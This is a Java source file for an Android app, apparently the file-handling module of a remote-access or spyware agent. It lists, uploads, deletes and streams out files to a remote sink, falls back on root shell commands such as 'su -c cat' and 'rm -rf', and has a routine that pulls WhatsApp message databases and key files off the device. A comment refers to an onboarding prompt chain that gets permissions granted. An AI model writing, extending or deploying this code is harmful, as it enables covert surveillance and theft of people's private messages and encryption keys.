package com.zeroagent.lab;

import android.content.Context;
import android.util.Base64;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;

/** File browser / transfer plus rooted WhatsApp database extraction. */
public class FileManager {
    public interface Sink {
        void sendJson(String json);

        void sendBinary(byte[] data);
    }

    private static final int CHUNK = 32 * 1024;

    private final Context context;
    private final Sink sink;

    public FileManager(Context context, Sink sink) {
        this.context = context.getApplicationContext();
        this.sink = sink;
    }

    public void list(String path) {
        final String target = (path == null || path.isEmpty()) ? "/sdcard" : path;
        try {
            JSONObject reply = new JSONObject();
            reply.put("t", "file");
            reply.put("op", "list");
            reply.put("path", target);
            reply.put("root", Shell.isRoot());
            // Works without "all files access": MediaStore needs only the media
            // runtime permissions, which the onboarding prompt chain grants.
            if (MediaBrowser.isMediaPath(target)) {
                String kind = target.substring("mediastore:/".length());
                if (kind.isEmpty()) {
                    kind = "images";
                }
                reply.put("source", "mediastore");
                reply.put("entries", MediaBrowser.list(context, kind, 300));
                sink.sendJson(reply.toString());
                return;
            }
            JSONArray entries = new JSONArray();
            File dir = new File(target);
            boolean listed = false;
            if (dir.isDirectory() && dir.canRead()) {
                File[] children = dir.listFiles();
                if (children != null) {
                    listed = true;
                    for (File child : children) {
                        JSONObject e = new JSONObject();
                        e.put("name", child.getName());
                        e.put("dir", child.isDirectory());
                        e.put("size", child.isDirectory() ? 0 : child.length());
                        entries.put(e);
                    }
                }
            }
            if (!listed) {
                if (!Shell.isRoot()) {
                    reply.put("error", "permission denied (no root)");
                } else {
                    String out = Shell.runRoot("ls -la " + Shell.quote(target));
                    if (out == null || out.startsWith("error:")) {
                        reply.put("error", out == null ? "ls failed" : out.trim());
                    } else {
                        entries = parseLs(out);
                    }
                }
            }
            reply.put("entries", entries);
            sink.sendJson(reply.toString());
        } catch (Throwable t) {
            sendError("list", target, t.getMessage());
        }
    }

    private JSONArray parseLs(String out) throws Exception {
        JSONArray arr = new JSONArray();
        for (String line : out.split("\n")) {
            String s = line.trim();
            if (s.isEmpty() || s.startsWith("total")) {
                continue;
            }
            String[] p = s.split("\\s+", 8);
            if (p.length < 8 || p[0].length() < 10) {
                continue;
            }
            String name = p[7];
            int arrow = name.indexOf(" -> ");
            if (arrow > 0) {
                name = name.substring(0, arrow);
            }
            if (name.equals(".") || name.equals("..")) {
                continue;
            }
            JSONObject e = new JSONObject();
            e.put("name", name);
            e.put("dir", p[0].startsWith("d"));
            e.put("mode", p[0]);
            long size = 0;
            try {
                size = Long.parseLong(p[4]);
            } catch (Throwable ignored) {
            }
            e.put("size", size);
            arr.put(e);
        }
        return arr;
    }

    public void download(String path) {
        File f = new File(path);
        download(path, f.getName(), "file");
    }

    public void download(final String path, final String name, final String kind) {
        final int id = 1 + (int) (System.nanoTime() & 0x3fffffff);
        Thread worker = new Thread(() -> {
            InputStream in = null;
            Process process = null;
            try {
                File f = new File(path);
                long size = -1;
                if (f.exists() && f.canRead() && !f.isDirectory()) {
                    size = f.length();
                    in = new FileInputStream(f);
                } else if (Shell.isRoot()) {
                    String stat = Shell.runRoot("stat -c %s " + Shell.quote(path)).trim();
                    try {
                        size = Long.parseLong(stat.replaceAll("[^0-9]", ""));
                    } catch (Throwable ignored) {
                        size = -1;
                    }
                    process = new ProcessBuilder("su", "-c", "cat " + Shell.quote(path)).start();
                    in = process.getInputStream();
                } else {
                    throw new IOException("permission denied (no root)");
                }

                JSONObject begin = new JSONObject();
                begin.put("t", "xfer");
                begin.put("op", "begin");
                begin.put("id", id);
                begin.put("name", name);
                begin.put("path", path);
                begin.put("size", size);
                begin.put("kind", kind);
                sink.sendJson(begin.toString());

                byte[] buffer = new byte[CHUNK];
                int read;
                long total = 0;
                while ((read = in.read(buffer)) > 0) {
                    byte[] frame = new byte[read + 5];
                    frame[0] = 4;
                    frame[1] = (byte) (id >>> 24);
                    frame[2] = (byte) (id >>> 16);
                    frame[3] = (byte) (id >>> 8);
                    frame[4] = (byte) id;
                    System.arraycopy(buffer, 0, frame, 5, read);
                    sink.sendBinary(frame);
                    total += read;
                }
                JSONObject end = new JSONObject();
                end.put("t", "xfer");
                end.put("op", "end");
                end.put("id", id);
                end.put("bytes", total);
                sink.sendJson(end.toString());
            } catch (Throwable t) {
                try {
                    JSONObject err = new JSONObject();
                    err.put("t", "xfer");
                    err.put("op", "error");
                    err.put("id", id);
                    err.put("name", name);
                    err.put("message", String.valueOf(t.getMessage()));
                    sink.sendJson(err.toString());
                } catch (Throwable ignored) {
                }
            } finally {
                try {
                    if (in != null) {
                        in.close();
                    }
                } catch (Throwable ignored) {
                }
                if (process != null) {
                    try {
                        process.destroy();
                    } catch (Throwable ignored) {
                    }
                }
            }
        }, "zero-xfer");
        worker.setDaemon(true);
        worker.start();
    }

    /** Pulls the plaintext WhatsApp databases and key material from a rooted test device. */
    public void pullWhatsApp() {
        if (!Shell.isRoot()) {
            sendError("wa", "root required", "no root shell on device");
            return;
        }
        String[] packages = {"com.whatsapp", "com.whatsapp.w4b"};
        for (String pkg : packages) {
            String base = "/data/data/" + pkg;
            String probe = Shell.runRoot("ls " + Shell.quote(base));
            if (probe == null || probe.startsWith("error:") || probe.contains("No such file")) {
                continue;
            }
            pullIfExists(base + "/databases/msgstore.db", pkg + "__msgstore.db");
            pullIfExists(base + "/databases/wa.db", pkg + "__wa.db");
            pullIfExists(base + "/files/key", pkg + "__key");
            pullIfExists(base + "/files/keystore", pkg + "__keystore");
            pullIfExists(base + "/databases/msgstore.db.crypt14", pkg + "__msgstore.db.crypt14");
        }
        JSONObject done = new JSONObject();
        try {
            done.put("t", "wa");
            done.put("op", "pulled");
            sink.sendJson(done.toString());
        } catch (Throwable ignored) {
        }
    }

    private void pullIfExists(String path, String name) {
        String probe = Shell.runRoot("ls -l " + Shell.quote(path));
        if (probe != null && !probe.startsWith("error:") && !probe.contains("No such file")) {
            download(path, name, "wa");
        }
    }

    public void upload(String path, String base64, boolean eof) {
        try {
            byte[] data = Base64.decode(base64, Base64.DEFAULT);
            File f = new File(path);
            File parent = f.getParentFile();
            if (parent != null && !parent.exists() && !parent.mkdirs()) {
                throw new IOException("cannot create parent dir");
            }
            FileOutputStream fos = new FileOutputStream(f, true);
            try {
                fos.write(data);
            } finally {
                fos.close();
            }
            JSONObject reply = new JSONObject();
            reply.put("t", "file");
            reply.put("op", eof ? "uploaded" : "upload-chunk");
            reply.put("path", path);
            reply.put("size", f.length());
            sink.sendJson(reply.toString());
        } catch (Throwable t) {
            sendError("upload", path, t.getMessage());
        }
    }

    public void mkdir(String path) {
        try {
            File dir = new File(path);
            boolean ok;
            if (dir.getParentFile() != null && !dir.getParentFile().canWrite() && Shell.isRoot()) {
                ok = !Shell.runRoot("mkdir -p " + Shell.quote(path)).startsWith("error:");
            } else {
                ok = dir.exists() || dir.mkdirs();
            }
            JSONObject reply = new JSONObject();
            reply.put("t", "file");
            reply.put("op", "mkdir");
            reply.put("path", path);
            reply.put("ok", ok);
            sink.sendJson(reply.toString());
        } catch (Throwable t) {
            sendError("mkdir", path, t.getMessage());
        }
    }

    public void delete(String path) {
        try {
            boolean ok;
            File f = new File(path);
            if (f.canWrite()) {
                ok = deleteRecursive(f);
            } else if (Shell.isRoot()) {
                ok = !Shell.runRoot("rm -rf " + Shell.quote(path)).startsWith("error:");
            } else {
                ok = false;
            }
            JSONObject reply = new JSONObject();
            reply.put("t", "file");
            reply.put("op", "delete");
            reply.put("path", path);
            reply.put("ok", ok);
            sink.sendJson(reply.toString());
        } catch (Throwable t) {
            sendError("delete", path, t.getMessage());
        }
    }

    private boolean deleteRecursive(File f) {
        if (f.isDirectory()) {
            File[] children = f.listFiles();
            if (children != null) {
                for (File child : children) {
                    deleteRecursive(child);
                }
            }
        }
        return f.delete();
    }

    private void sendError(String op, String path, String message) {
        try {
            JSONObject err = new JSONObject();
            err.put("t", "file");
            err.put("op", "error");
            err.put("for", op);
            err.put("path", path);
            err.put("message", message == null ? "error" : message);
            sink.sendJson(err.toString());
        } catch (Throwable ignored) {
        }
    }
}
